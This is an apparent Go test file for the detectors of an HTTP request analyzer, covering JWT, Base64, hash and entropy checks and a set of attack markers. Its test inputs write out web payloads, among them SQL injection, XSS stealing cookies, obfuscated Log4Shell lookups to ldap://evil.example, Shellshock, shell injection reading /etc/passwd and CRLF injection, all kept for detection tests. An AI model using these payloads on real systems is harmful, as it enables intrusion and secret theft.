// SPDX-FileCopyrightText: The Skopos Authors
// SPDX-License-Identifier: Apache-2.0

package analysis

import (
	"bytes"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/Koebes26/skopos/internal/rawhttp"
)

func analyze(head, body string) Result {
	return Analyze(Input{Head: []byte(head), Body: []byte(body), BodyIn: InBody})
}

// req builds a head with the target and header lines given.
func req(target string, fields ...string) string {
	return "GET " + target + " HTTP/1.1\r\n" + strings.Join(append(fields, ""), "\r\n") + "\r\n"
}

func post(contentType, body string) (string, string) {
	return "POST / HTTP/1.1\r\nContent-Type: " + contentType + "\r\n\r\n", body
}

// of returns the findings with a code.
func of(r Result, code string) []Finding {
	var out []Finding
	for _, f := range r.Findings {
		if f.Code == code {
			out = append(out, f)
		}
	}
	return out
}

func codes(r Result) string {
	var cs []string
	for _, f := range r.Findings {
		c := f.Code
		if f.Variant != "" {
			c += "/" + f.Variant
		}
		if f.Parent >= 0 {
			c = fmt.Sprintf("%d>%s", f.Parent, c)
		}
		cs = append(cs, c)
	}
	return strings.Join(cs, " ")
}

// one returns the only finding with a code, or fails.
func one(t *testing.T, r Result, code string) Finding {
	t.Helper()
	fs := of(r, code)
	if len(fs) != 1 {
		t.Fatalf("%d findings %s, want 1: %s", len(fs), code, codes(r))
	}
	return fs[0]
}

func at(s string, f Finding) string {
	return s[f.Start:f.End]
}

func TestJWT(t *testing.T) {
	header := base64.RawURLEncoding.EncodeToString([]byte(`{"alg": "None","typ":"JWT"}`))
	payload := base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"admin","exp":4102444800}`))
	jwt := header + "." + payload + "."
	head := req("/", "Authorization: Bearer "+jwt)
	r := analyze(head, "")
	if got := codes(r); got != "jwt/alg_none jwt_header jwt_payload" {
		t.Fatalf("findings %s", got)
	}
	if f := one(t, r, CodeJWT); at(head, f) != jwt || f.In != InHead || f.Decoded != nil {
		t.Errorf("jwt %+v", f)
	}
	if f := one(t, r, CodeJWTHeader); at(head, f) != header || string(f.Decoded) != `{"alg": "None","typ":"JWT"}` {
		t.Errorf("header %+v", f)
	}
	if f := one(t, r, CodeJWTPayload); at(head, f) != payload || string(f.Decoded) != `{"sub":"admin","exp":4102444800}` {
		t.Errorf("payload %+v", f)
	}
	// A signed token has no variant; a token whose segments do not decode
	// is no JWT.
	signed := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"HS256"}`)) + "." + payload + ".c2lnbmF0dXJlLWJ5dGVz"
	if f := one(t, analyze(req("/", "X: "+signed), ""), CodeJWT); f.Variant != "" {
		t.Errorf("signed %+v", f)
	}
	if fs := of(analyze(req("/", "X: eyJhb.eyJzdWIi.x"), ""), CodeJWT); len(fs) != 0 {
		t.Errorf("not JSON: %+v", fs)
	}
}

func TestBasicAuth(t *testing.T) {
	head := req("/", "authorization:  basic  dXNlcjpwQHNz")
	f := one(t, analyze(head, ""), CodeBase64)
	if f.Variant != "basic_auth" || at(head, f) != "dXNlcjpwQHNz" || string(f.Decoded) != "user:p@ss" {
		t.Errorf("basic %+v", f)
	}
	// Short and unpadded credentials are decoded as well; what does not
	// decode is left alone.
	if f := one(t, analyze(req("/", "Proxy-Authorization: Basic YTpi"), ""), CodeBase64); string(f.Decoded) != "a:b" {
		t.Errorf("short %+v", f)
	}
	if r := analyze(req("/", "Authorization: Basic ***"), ""); len(r.Findings) != 0 {
		t.Errorf("not Base64: %s", codes(r))
	}
}

func TestBase64(t *testing.T) {
	text := base64.StdEncoding.EncodeToString([]byte("hello world, this is it"))
	head := req("/?d=" + text)
	f := one(t, analyze(head, ""), CodeBase64)
	if f.Variant != "text" || at(head, f) != text || string(f.Decoded) != "hello world, this is it" {
		t.Errorf("text %+v", f)
	}
	// Base64url without padding, a piece of a path, and a file format.
	url := base64.RawURLEncoding.EncodeToString([]byte("<?xml version=\"1.0\"?>"))
	head = req("/api/" + url + "/x")
	if f := one(t, analyze(head, ""), CodeBase64); at(head, f) != url {
		t.Errorf("path piece %+v, want %q", f, url)
	}
	gz := base64.StdEncoding.EncodeToString(append([]byte{0x1f, 0x8b, 8, 0}, bytes.Repeat([]byte{0xee}, 20)...))
	if f := one(t, analyze("POST / HTTP/1.1\r\n\r\n", "data="+gz), CodeBase64); f.Variant != "gzip" || f.In != InBody {
		t.Errorf("gzip %+v", f)
	}
	// A loose decoder would take these: unused bits that are not zero, and
	// padding that does not fit the length.
	loose := []byte(base64.RawStdEncoding.EncodeToString([]byte("hello world, this is it!!")))
	loose[len(loose)-1]++
	padded := base64.RawStdEncoding.EncodeToString([]byte("hello world, this is it")) + "=="
	// Words, control characters and random bytes are not reported as Base64.
	for _, s := range []string{
		"/?w=" + string(loose),
		"/?w=" + padded,
		"/?w=" + base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{0x01, 0x02, 0x03}, 8)),
		"/?w=aGVsbG8gd29ybA==", // 10 bytes
		"/?w=Supercalifragilisticexpialidocious",
		"/?w=" + base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{0x01, 0xfe, 0x80}, 8)),
		"/?w=aGVsbG8gd29ybGQ", // too short
		"/?w=aGVsbG8gd29ybGQsIHRoaXMgaXM_dGV4dA+x",
	} {
		if fs := of(analyze(req(s), ""), CodeBase64); len(fs) != 0 {
			t.Errorf("%s: %+v", s, fs)
		}
	}
}

func TestHexAndHashes(t *testing.T) {
	for in, want := range map[string]string{
		"d41d8cd98f00b204e9800998ecf8427e":                             "hash/md5",
		"DA39A3EE5E6B4B0D3255BFEF95601890AFD80709":                     "hash/sha1",
		strings.Repeat("ab12", 16):                                     "hash/sha256",
		strings.Repeat("ab12", 32):                                     "hash/sha512",
		"$2b$12$R9h/cIPz0gi.URNNX3kh2OPST9/PgBkqquzi.Ss7KIUgO2t0jWMUW": "hash/bcrypt",
		"$6$rounds=5000$saltsalt$abcdefghijklmnop":                     "hash/sha512_crypt",
		"$argon2id$v=19$m=65536,t=3,p=4$c29tZXNhbHQ$abc":               "hash/argon2",
		"2f6574632f706173737764000102030405":                           "hex",
		// Mixed case, decimal digits only, letters only, odd length.
		"d41d8cd98f00b204E9800998ecf8427e":  "",
		"12345678901234567890123456789012":  "",
		"abcdefabcdefabcdefabcdefabcdefab":  "",
		"2f6574632f70617373776400010203040": "",
		"2f6574632f70617373776400010203":    "",
	} {
		r := analyze(req("/", "X-Token: "+in), "")
		if got := codes(r); got != want {
			t.Errorf("%s: %s, want %s", in, got, want)
		}
	}
	if f := one(t, analyze(req("/", "X: 2f6574632f706173737764000102030405"), ""), CodeHex); string(f.Decoded) != "/etc/passwd\x00\x01\x02\x03\x04\x05" {
		t.Errorf("hex %+v", f)
	}
}

func TestEntropy(t *testing.T) {
	// Random characters, put together for this test.
	random := "q7Zr2LmX9vKp4TnB8wYc1JdF6hGs3QeA0uVi5"
	head := req("/", "X-Value: "+random)
	if f := one(t, analyze(head, ""), CodeHighEntropy); f.Variant != "token" || at(head, f) != random {
		t.Errorf("token %+v", f)
	}
	for _, s := range []string{
		"550e8400-e29b-41d4-a716-446655440000",
		"Content-Security-Policy-Report-Only",
		"q7Zr2LmX9vKp4TnB8wYc1JdF6hGs3Qe", // 31 characters
	} {
		if r := analyze(req("/", "X: "+s), ""); len(r.Findings) != 0 {
			t.Errorf("%s: %s", s, codes(r))
		}
	}

	// Bytes that look random, the same in every run.
	noise := make([]byte, 0, 256)
	for i := range byte(8) {
		sum := sha256.Sum256([]byte{i})
		noise = append(noise, sum[:]...)
	}
	r := Analyze(Input{Head: []byte("POST / HTTP/1.1\r\n\r\n"), Body: noise, BodyIn: InBody})
	if f := of(r, CodeHighEntropy); len(f) == 0 || f[0].Variant != "body" || f[0].Start != 0 || f[0].End != 256 {
		t.Errorf("random body %s", codes(r))
	}
	if r := Analyze(Input{Head: []byte("POST / HTTP/1.1\r\n\r\n"), Body: noise[:255], BodyIn: InBody}); len(of(r, CodeHighEntropy)) != 0 &&
		of(r, CodeHighEntropy)[0].Variant == "body" {
		t.Errorf("short body %s", codes(r))
	}
	prose := strings.Repeat("The quick brown fox jumps over the lazy dog, again and again. ", 20)
	if r := analyze("POST / HTTP/1.1\r\n\r\n", prose); len(r.Findings) != 0 {
		t.Errorf("prose %s", codes(r))
	}
}

func TestAttackMarkers(t *testing.T) {
	for _, tc := range []struct {
		name, head, body string
		want             string
	}{
		{"traversal", req("/a/../../x"), "", "path_traversal path_traversal"},
		{"encoded traversal", req("/a/%2e%2e%2fx"), "", "percent_encoding/unreserved path_traversal"},
		{"overlong traversal", req("/a/%c0%ae%c0%ae/x"), "", "path_traversal"},
		{"traversal at the end", req("/a/.."), "", "path_traversal"},
		{"probe", req("/.env"), "", "probe_path"},
		{"probe passwd", req("/x/../etc/passwd"), "", "path_traversal probe_path"},
		{"no probe", req("/.environment"), "", ""},
		{"probe only in the path", req("/", "X: /.env"), "", ""},
		{"union", req("/?q=1+UNION+ALL+SELECT+1"), "", "sql_injection"},
		{"tautology", req("/", "X: ' OR 'a'='a"), "", "sql_injection"},
		{"sleep", req("/", "X: 1 and sleep(5)"), "", "sql_injection"},
		{"comment", req("/", "X: admin'--"), "", "sql_injection"},
		{"no sql in JSON", "POST / HTTP/1.1\r\n\r\n", `{"or":"x","color":"#ff0000"}`, ""},
		{"xss", req("/", "X: <script>alert(1)</script>"), "", "xss xss"},
		{"xss handler", "POST / HTTP/1.1\r\n\r\n", `<img src=x onerror=alert(document.cookie)>`, "xss xss xss"},
		{"template", req("/?n={{7*7}}"), "", "template_injection"},
		{"template erb", "POST / HTTP/1.1\r\n\r\n", "<%= 7*7 %>", "template_injection"},
		{"jndi", req("/", "User-Agent: ${jndi:ldap://x.example/a}"), "", "log4shell/jndi"},
		{"jndi lower", req("/", "X: ${${lower:j}ndi:ldap://x}"), "", "log4shell/jndi"},
		{"jndi defaults", req("/", "X: ${${::-j}${::-n}${::-d}${::-i}:rmi://x}"), "", "log4shell/jndi"},
		{"jndi env default", req("/", "X: ${${env:NOPE:-j}ndi${env:NOPE:-:}ldap://x}"), "", "log4shell/jndi"},
		{"jndi upper case", req("/", "X: ${JnDi:dns://x}"), "", "log4shell/jndi"},
		{"lookup", req("/", "X: ${env:AWS_SECRET_ACCESS_KEY}"), "", "log4shell/lookup"},
		{"plain template", req("/", "X: ${name}"), "", "template_injection"},
		{"no jndi through an unknown lookup", req("/", "X: ${${env:NOPE}jndi:x}"), "", "template_injection"},
		{"crlf", req("/?r=%0d%0aSet-Cookie:x"), "", "percent_encoding/control crlf_injection crlf_injection"},
		{"crlf double", req("/x%250aY"), "", "percent_encoding/double crlf_injection"},
		{"crlf unicode", req("/x%E5%98%8A%E5%98%8DY"), "", "crlf_injection crlf_injection"},
		{"no crlf in a body", "POST / HTTP/1.1\r\n\r\n", "text=a%0d%0ab", ""},
		{"shell", "POST / HTTP/1.1\r\n\r\n", "host=x;cat /etc/passwd", "shell_injection"},
		{"shell subst", "POST / HTTP/1.1\r\n\r\n", "name=$(whoami)", "shell_injection"},
		{"bin sh", req("/", "X: () { :; }; /bin/bash -c id"), "", "shell_injection shell_injection"},
		{"no shell in a query", req("/?cat=books&id=3"), "", ""},
		{"no shell in a cookie", req("/", "Cookie: a=1; sh=2"), "", ""},
		{"oast", req("/", "X: abc123.oastify.com"), "", "oast_domain/burp_collaborator"},
		{"oast interactsh", "POST / HTTP/1.1\r\n\r\n", "ping c0ffee.oast.fun", "oast_domain/interactsh"},
		{"no oast", req("/", "X: a.oast.funny.example b.oastify.community"), "", ""},
		{"no oast in a longer name", req("/", "X: a.oast.fun.example"), "", ""},
		{"oast fully qualified", req("/", "X: a.oast.fun. b"), "", "oast_domain/interactsh"},
		{"scanner", req("/", "User-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)"), "", "scanner_user_agent/nmap"},
		{"ffuf", req("/", "User-Agent: Fuzz Faster U Fool v2.1.0"), "", "scanner_user_agent/ffuf"},
		{"scanner only in User-Agent", req("/", "X: sqlmap"), "", ""},
		{"ordinary request", req("/index.html?page=2&sort=name", "Host: example.com", "User-Agent: Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0",
			"Accept: text/html,application/xhtml+xml;q=0.9", "Accept-Language: de-DE,de;q=0.8", "Referer: https://example.com/a%20b",
			"Cookie: session=abc; theme=dark"), "", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := codes(analyze(tc.head, tc.body)); got != tc.want {
				t.Errorf("%s, want %s", got, tc.want)
			}
		})
	}
}

func TestAttackOffsets(t *testing.T) {
	head := req("/a", "User-Agent: sqlmap/1.7", "X: ${jndi:ldap://x} and {{7*7}}")
	r := analyze(head, "")
	if f := one(t, r, CodeScannerAgent); at(head, f) != "sqlmap" {
		t.Errorf("scanner %+v", f)
	}
	if f := one(t, r, CodeLog4Shell); at(head, f) != "${jndi:ldap://x}" {
		t.Errorf("lookup %+v", f)
	}
	if f := one(t, r, CodeTemplate); at(head, f) != "{{7*7}}" {
		t.Errorf("template %+v", f)
	}
	// A host name before a callback domain is taken up to a bound.
	long := strings.Repeat("a", 300) + ".oastify.com"
	if f := one(t, analyze(req("/", "X: "+long), ""), CodeOASTDomain); f.End-f.Start != maxHostPrefix+len(".oastify.com") {
		t.Errorf("long host %+v", f)
	}
	// An unclosed lookup ends at the bound of one expression.
	open := req("/", "X: ${jndi:"+strings.Repeat("a", 2*maxLookup))
	if f := one(t, analyze(open, ""), CodeLog4Shell); f.End-f.Start != maxLookup {
		t.Errorf("unclosed %+v", f)
	}
}

func TestPercentEncoding(t *testing.T) {
	for target, want := range map[string]string{
		"/%61dmin":              "percent_encoding/unreserved",
		"/?a=%00":               "percent_encoding/control",
		"/?a=%2541":             "percent_encoding/double",
		"/?a=hello%20world%2F1": "",
		"/?a=%zz":               "",
		"/?%61=1":               "percent_encoding/unreserved",
	} {
		if got := codes(analyze(req(target), "")); got != want {
			t.Errorf("%s: %s, want %s", target, got, want)
		}
	}
	head := req("/?a=%2561b")
	f := one(t, analyze(head, ""), CodePercentEncoding)
	if at(head, f) != "%2561b" || string(f.Decoded) != "ab" {
		t.Errorf("double %+v, decoded %q", f, f.Decoded)
	}
}

func TestDecodedMarkers(t *testing.T) {
	// Markers that only the decoded value shows cover the raw value and
	// carry the decoded bytes.
	head := req("/?q=1%27%20union%20select%201")
	f := one(t, analyze(head, ""), CodeSQLInjection)
	if at(head, f) != "1%27%20union%20select%201" || string(f.Decoded) != "1' union select 1" {
		t.Errorf("decoded %+v %q", f, f.Decoded)
	}
	// Plus is a space in a query, and double encoding is decoded twice.
	if f := one(t, analyze(req("/?q=1'+or+'1'%3D'1"), ""), CodeSQLInjection); string(f.Decoded) != "1' or '1'='1" {
		t.Errorf("plus %q", f.Decoded)
	}
	if f := one(t, analyze(req("/?q=%253Cscript%253E"), ""), CodeXSS); string(f.Decoded) != "<script>" {
		t.Errorf("twice %q", f.Decoded)
	}
	// A probe path hidden in escapes, and a header value.
	if f := one(t, analyze(req("/%2e%65nv"), ""), CodeProbePath); string(f.Decoded) != "/.env" {
		t.Errorf("probe %q", f.Decoded)
	}
	if f := one(t, analyze(req("/", "Referer: %24%7Bjndi:ldap://x%7D"), ""), CodeLog4Shell); f.Variant != "jndi" || string(f.Decoded) != "${jndi:ldap://x}" {
		t.Errorf("header %+v", f)
	}
	if r := analyze(req("/", "Referer: %24%7Bjndi:ldap://x%7D"), ""); len(of(r, CodeTemplate)) != 0 {
		t.Errorf("template beside a lookup: %s", codes(r))
	}
	// What the raw bytes show already is not reported again.
	if r := analyze(req("/?q=<script>%20"), ""); len(of(r, CodeXSS)) != 1 {
		t.Errorf("twice: %s", codes(r))
	}
	// A form body is decoded; another body is not.
	h, b := post("application/x-www-form-urlencoded; charset=utf-8", "a=1&q=%3Cscript%3E")
	if f := one(t, analyze(h, b), CodeXSS); f.In != InBody || b[f.Start:f.End] != "%3Cscript%3E" || string(f.Decoded) != "<script>" {
		t.Errorf("form %+v", f)
	}
	h, b = post("text/plain", "a=1&q=%3Cscript%3E")
	if r := analyze(h, b); len(of(r, CodeXSS)) != 0 {
		t.Errorf("text body: %s", codes(r))
	}
}

func TestDecodedChildren(t *testing.T) {
	// Base64 that hides a lookup: the lookup is found in the decoded bytes,
	// with offsets into them.
	inner := "() ${jndi:ldap://evil.example/x}"
	head := req("/", "X-Data: "+base64.StdEncoding.EncodeToString([]byte(inner)))
	r := analyze(head, "")
	if got := codes(r); got != "base64/text 0>log4shell/jndi" {
		t.Fatalf("findings %s", got)
	}
	if f := r.Findings[1]; f.In != InDecoded || inner[f.Start:f.End] != "${jndi:ldap://evil.example/x}" {
		t.Errorf("child %+v", f)
	}
	// Two levels: Base64 in Base64 is decoded twice; the second decoded
	// bytes are not searched again.
	level2 := base64.StdEncoding.EncodeToString([]byte("<script>alert(1)</script> hidden twice"))
	level1 := base64.StdEncoding.EncodeToString([]byte("note: " + level2))
	r = analyze(req("/", "X: "+level1), "")
	if got := codes(r); got != "base64/text 0>base64/text" {
		t.Fatalf("findings %s", got)
	}
	if f := r.Findings[1]; string(f.Decoded) != "<script>alert(1)</script> hidden twice" {
		t.Errorf("second level %q", f.Decoded)
	}
	// JWT payloads are searched too.
	payload := base64.RawURLEncoding.EncodeToString([]byte(`{"name":"' or 1=1--"}`))
	jwt := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"HS256"}`)) + "." + payload + ".c2ln"
	if got := codes(analyze(req("/", "X: "+jwt), "")); got != "jwt jwt_header jwt_payload 2>sql_injection" {
		t.Errorf("JWT: %s", got)
	}
}

func TestLimits(t *testing.T) {
	head := []byte("POST / HTTP/1.1\r\n\r\n")
	r := Analyze(Input{Head: head, Body: []byte(strings.Repeat("../", 1000)), BodyIn: InBody})
	if len(r.Findings) != MaxFindings || r.Dropped != 1000-MaxFindings {
		t.Errorf("%d findings, %d dropped", len(r.Findings), r.Dropped)
	}
	if f := r.Findings[0]; f.Start != 0 || f.End != 3 {
		t.Errorf("first %+v: findings are ordered by offset", f)
	}

	// The decoded bytes are cut per finding and per request.
	blob := base64.StdEncoding.EncodeToString(bytes.Repeat([]byte("text, "), 1000))
	r = Analyze(Input{Head: head, Body: []byte(strings.Repeat(blob+" ", 20)), BodyIn: InBody})
	fs := of(r, CodeBase64)
	if len(fs) != 20 {
		t.Fatalf("%d blobs: %s", len(fs), codes(r))
	}
	total := 0
	for i, f := range fs {
		total += len(f.Decoded)
		if f.DecodedSize != 6000 || !f.Truncated || len(f.Decoded) > MaxDecodedBytes {
			t.Errorf("blob %d: size %d, kept %d, truncated %v", i, f.DecodedSize, len(f.Decoded), f.Truncated)
		}
	}
	if total != MaxDecodedTotal || fs[19].Decoded != nil {
		t.Errorf("kept %d of decoded bytes in all, last %d", total, len(fs[19].Decoded))
	}

	// Only the first MiB of a body is analyzed.
	big := append(bytes.Repeat([]byte("a"), MaxBodyBytes), []byte("<script>")...)
	r = Analyze(Input{Head: head, Body: big, BodyIn: InBodyDecoded})
	if got := codes(r); got != "analysis_partial" {
		t.Errorf("findings %s", got)
	}
	if f := r.Findings[0]; f.In != InBodyDecoded || f.Start != MaxBodyBytes || f.End != len(big) {
		t.Errorf("partial %+v", f)
	}
}

func TestHostileInput(t *testing.T) {
	inputs := []string{
		"\x00\x00\x00",
		"GET /\xff\xfe\x00?a=%\x00%f HTTP/1.1\r\nX: \xc3\x28 ${\x00jndi:}\r\n\r\n",
		"GET / HTTP/1.1\r\nX: " + strings.Repeat("A", 70000) + "\r\n\r\n",
		"GET / HTTP/1.1\r\nX: " + strings.Repeat("${", 30000) + "\r\n\r\n",
		"GET / HTTP/1.1\r\nX: " + strings.Repeat("${${lower:j}", 5000) + "\r\n\r\n",
		"GET /" + strings.Repeat("%25", 20000) + " HTTP/1.1\r\n\r\n",
		"GET / HTTP/1.1\r\nAuthorization: Basic\r\nAuthorization: basic \r\nUser-Agent:\r\n\r\n",
		"GET / HTTP/1.1\r\nX: folded\r\n " + strings.Repeat("eyJ", 1000) + "\r\n\r\n",
	}
	for i, in := range inputs {
		r := Analyze(Input{Head: []byte(in), Body: []byte(in), BodyIn: InBody})
		checkResult(t, []byte(in), []byte(in), r)
		if len(of(r, CodeFailed)) > 0 {
			t.Errorf("input %d: the analysis failed", i)
		}
	}
}

func TestFailureIsAFinding(t *testing.T) {
	// A parsed head that does not fit the bytes makes a detector slice out
	// of range; the analysis reports that and does not panic.
	h := rawhttp.ParseHead([]byte("GET /a-much-longer-target-than-the-head HTTP/1.1\r\nX: y\r\n\r\n"))
	r := Analyze(Input{Head: []byte("GET / HTTP/1.1\r\n\r\n"), Parsed: &h})
	if got := codes(r); got != "analysis_failed" || r.Findings[0].In != InNone || strings.Join(r.Codes, " ") != "analysis_failed" {
		t.Errorf("findings %s, codes %v", got, r.Codes)
	}
}

// A sender cannot hide the marker of an attack behind harmless findings:
// the codes count every finding, and attack markers take the reported
// places first.
func TestAttacksSurviveTheLimits(t *testing.T) {
	hex := "0123456789abcdef0123456789abcdef"
	var fields []string
	for range MaxFindings {
		fields = append(fields, "X-H: "+hex)
	}
	r := analyze(req("/", fields...), "' OR 1=1 --")
	if len(r.Findings) != MaxFindings || r.Dropped == 0 {
		t.Fatalf("%d findings, %d dropped", len(r.Findings), r.Dropped)
	}
	if len(of(r, CodeSQLInjection)) == 0 {
		t.Errorf("the attack marker lost its place to hashes: %v", r.Codes)
	}
	if strings.Join(r.Codes, " ") != "hash sql_injection" {
		t.Errorf("codes %v", r.Codes)
	}
	// The order stays by part and offset.
	if last := r.Findings[len(r.Findings)-1]; last.Code != CodeSQLInjection || last.In != InBody {
		t.Errorf("last finding %+v", last)
	}

	// Beyond the findings held while collecting, an attack marker is still
	// collected, because markers are searched before tokens.
	body := strings.Repeat(hex+" ", maxCollected+10) + "<script>alert(1)</script>"
	r = analyze(req("/"), body)
	if len(of(r, CodeXSS)) == 0 || !strings.Contains(strings.Join(r.Codes, " "), "xss") {
		t.Errorf("xss after %d hashes: codes %v, %d dropped", maxCollected, r.Codes, r.Dropped)
	}

	// More markers than are collected: the codes still name the marker
	// that comes after them.
	r = analyze(req("/"), strings.Repeat("../", maxCollected+10)+"<script>alert(1)</script>")
	if !strings.Contains(strings.Join(r.Codes, " "), "xss") || len(of(r, CodeXSS)) != 0 {
		t.Errorf("xss after %d markers: codes %v, reported %d", maxCollected, r.Codes, len(of(r, CodeXSS)))
	}

	// An unsigned token is a code of its own in the codes.
	unsigned := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"none"}`)) + "." +
		base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"1234567890"}`)) + "."
	r = analyze(req("/", "Authorization: Bearer "+unsigned), "")
	if !strings.Contains(strings.Join(r.Codes, " "), CodeJWTAlgNone) {
		t.Errorf("codes of an unsigned token: %v", r.Codes)
	}
}

// A Log4j lookup that the raw bytes show already keeps the template marker
// away from the decoded form of its value too.
func TestLookupInEncodedValue(t *testing.T) {
	r := analyze(req("/?x=${jndi:ldap://a%2eb/c}"), "")
	if len(of(r, CodeLog4Shell)) == 0 || len(of(r, CodeTemplate)) != 0 {
		t.Errorf("findings %s", codes(r))
	}
}

// TestWorstCase bounds the time of the slowest inputs found: a body of the
// largest size made of what the detectors match most often. It is a guard
// against a detector that is not linear, not a benchmark.
func TestWorstCase(t *testing.T) {
	head := []byte("POST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n")
	for _, unit := range []string{
		"../", "${", "${${lower:j}", "a=%2541&", "' or 1=1-- ", "eyJhbGciOi.eyJ.", "%0d", "A",
		"{{", "<%", "#{", "' or ", "union/*", "$2b$", ".oast.fun", "a.", "<script ", "%e5%98%8a",
		"a\u200b", "\u202e", "\U000E0061", "a=%E2%80%8B&", "a=%F3%A0%81%A1&", "\U0001F3F4\U000E0067\U000E0062",
	} {
		size := MaxBodyBytes
		if raceEnabled {
			// Still far too long for a detector that is quadratic.
			size /= 16
		}
		body := bytes.Repeat([]byte(unit), size/len(unit)+1)
		start := time.Now()
		r := Analyze(Input{Head: head, Body: body, BodyIn: InBody})
		elapsed := time.Since(start)
		t.Logf("%q: %v, %d findings, %d dropped", unit, elapsed, len(r.Findings), r.Dropped)
		if elapsed > 10*time.Second {
			t.Errorf("%q took %v", unit, elapsed)
		}
	}
}

// checkResult holds the invariants of every result.
func checkResult(t *testing.T, head, body []byte, r Result) {
	t.Helper()
	if len(r.Findings) > MaxFindings || r.Dropped < 0 {
		t.Fatalf("%d findings, %d dropped", len(r.Findings), r.Dropped)
	}
	analyzed := min(len(body), MaxBodyBytes)
	decoded := 0
	for i, f := range r.Findings {
		decoded += len(f.Decoded)
		if len(f.Decoded) > MaxDecodedBytes || len(f.Decoded) > f.DecodedSize || f.Truncated != (f.Decoded == nil && f.DecodedSize > 0 || len(f.Decoded) < f.DecodedSize) {
			t.Fatalf("finding %d: decoded %d of %d, truncated %v", i, len(f.Decoded), f.DecodedSize, f.Truncated)
		}
		if f.Start < 0 || f.End < f.Start {
			t.Fatalf("finding %d: range %d–%d", i, f.Start, f.End)
		}
		limit := 0
		switch f.In {
		case InHead:
			limit = len(head)
		case InBodyDecompressed:
			t.Fatalf("finding %d in a body that was not decompressed", i)
		case InBody, InBodyDecoded:
			limit = analyzed
			if f.Code == CodePartial {
				limit = len(body)
			}
		case InDecoded:
			if f.Parent < 0 || f.Parent >= i {
				t.Fatalf("finding %d: parent %d", i, f.Parent)
			}
			limit = r.Findings[f.Parent].DecodedSize
		case InNone:
		}
		if f.In != InDecoded && f.Parent != -1 {
			t.Fatalf("finding %d in %q with parent %d", i, f.In, f.Parent)
		}
		if f.End > limit {
			t.Fatalf("finding %d %s ends at %d beyond %d", i, f.Code, f.End, limit)
		}
	}
	if decoded > MaxDecodedTotal {
		t.Fatalf("%d decoded bytes", decoded)
	}
}

func FuzzAnalyze(f *testing.F) {
	f.Add([]byte(req("/?a=%2541&b=1'+or+1=1--", "Authorization: Basic dXNlcjpwYXNz", "X: ${${lower:j}ndi:x}")), []byte("q=%3Cscript%3E"), false)
	f.Add([]byte("POST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n"), []byte("a=eyJhbGciOiJub25lIn0.eyJzdWIiOjF9."), true)
	f.Add([]byte("GET /\x00 HTTP/1.1\r\nX: \xff\r\n folded\r\n\r\n"), []byte("\x1f\x8b\x00"), false)
	f.Add([]byte(req("/?q=ad%E2%80%8Bmin%F3%A0%81%A8", "X-Forwarded-For: 1.2.3.4", "X-Original-URL: /a")), []byte("a\u200bb\u202e\U0001F3F4\U000E0067\U000E0062\U000E007F\U000E0068\xf3\xa0"), true)
	f.Fuzz(func(t *testing.T, head, body []byte, decoded bool) {
		in := InBody
		var conn *TLS
		if decoded {
			in = InBodyDecoded
			conn = &TLS{Version: tls.VersionTLS10, CipherSuite: tls.TLS_RSA_WITH_RC4_128_SHA}
		}
		h, b := bytes.Clone(head), bytes.Clone(body)
		r := Analyze(Input{Head: head, Body: body, BodyIn: in, TLS: conn, TrustedPeer: !decoded})
		if !bytes.Equal(h, head) || !bytes.Equal(b, body) {
			t.Fatal("input changed")
		}
		if len(of(r, CodeFailed)) > 0 {
			t.Fatal("a detector panicked")
		}
		checkResult(t, head, body, r)
	})
}

func FuzzHidesJNDI(f *testing.F) {
	f.Add([]byte("${${lower:j}${::-n}di:x}"))
	f.Fuzz(func(t *testing.T, in []byte) {
		findLog4Shell(in, func(s, e int, _ string) {
			if s < 0 || e > len(in) || e-s > maxLookup || !bytes.HasPrefix(in[s:], []byte("${")) {
				t.Fatalf("match %d–%d of %d", s, e, len(in))
			}
		})
	})
}
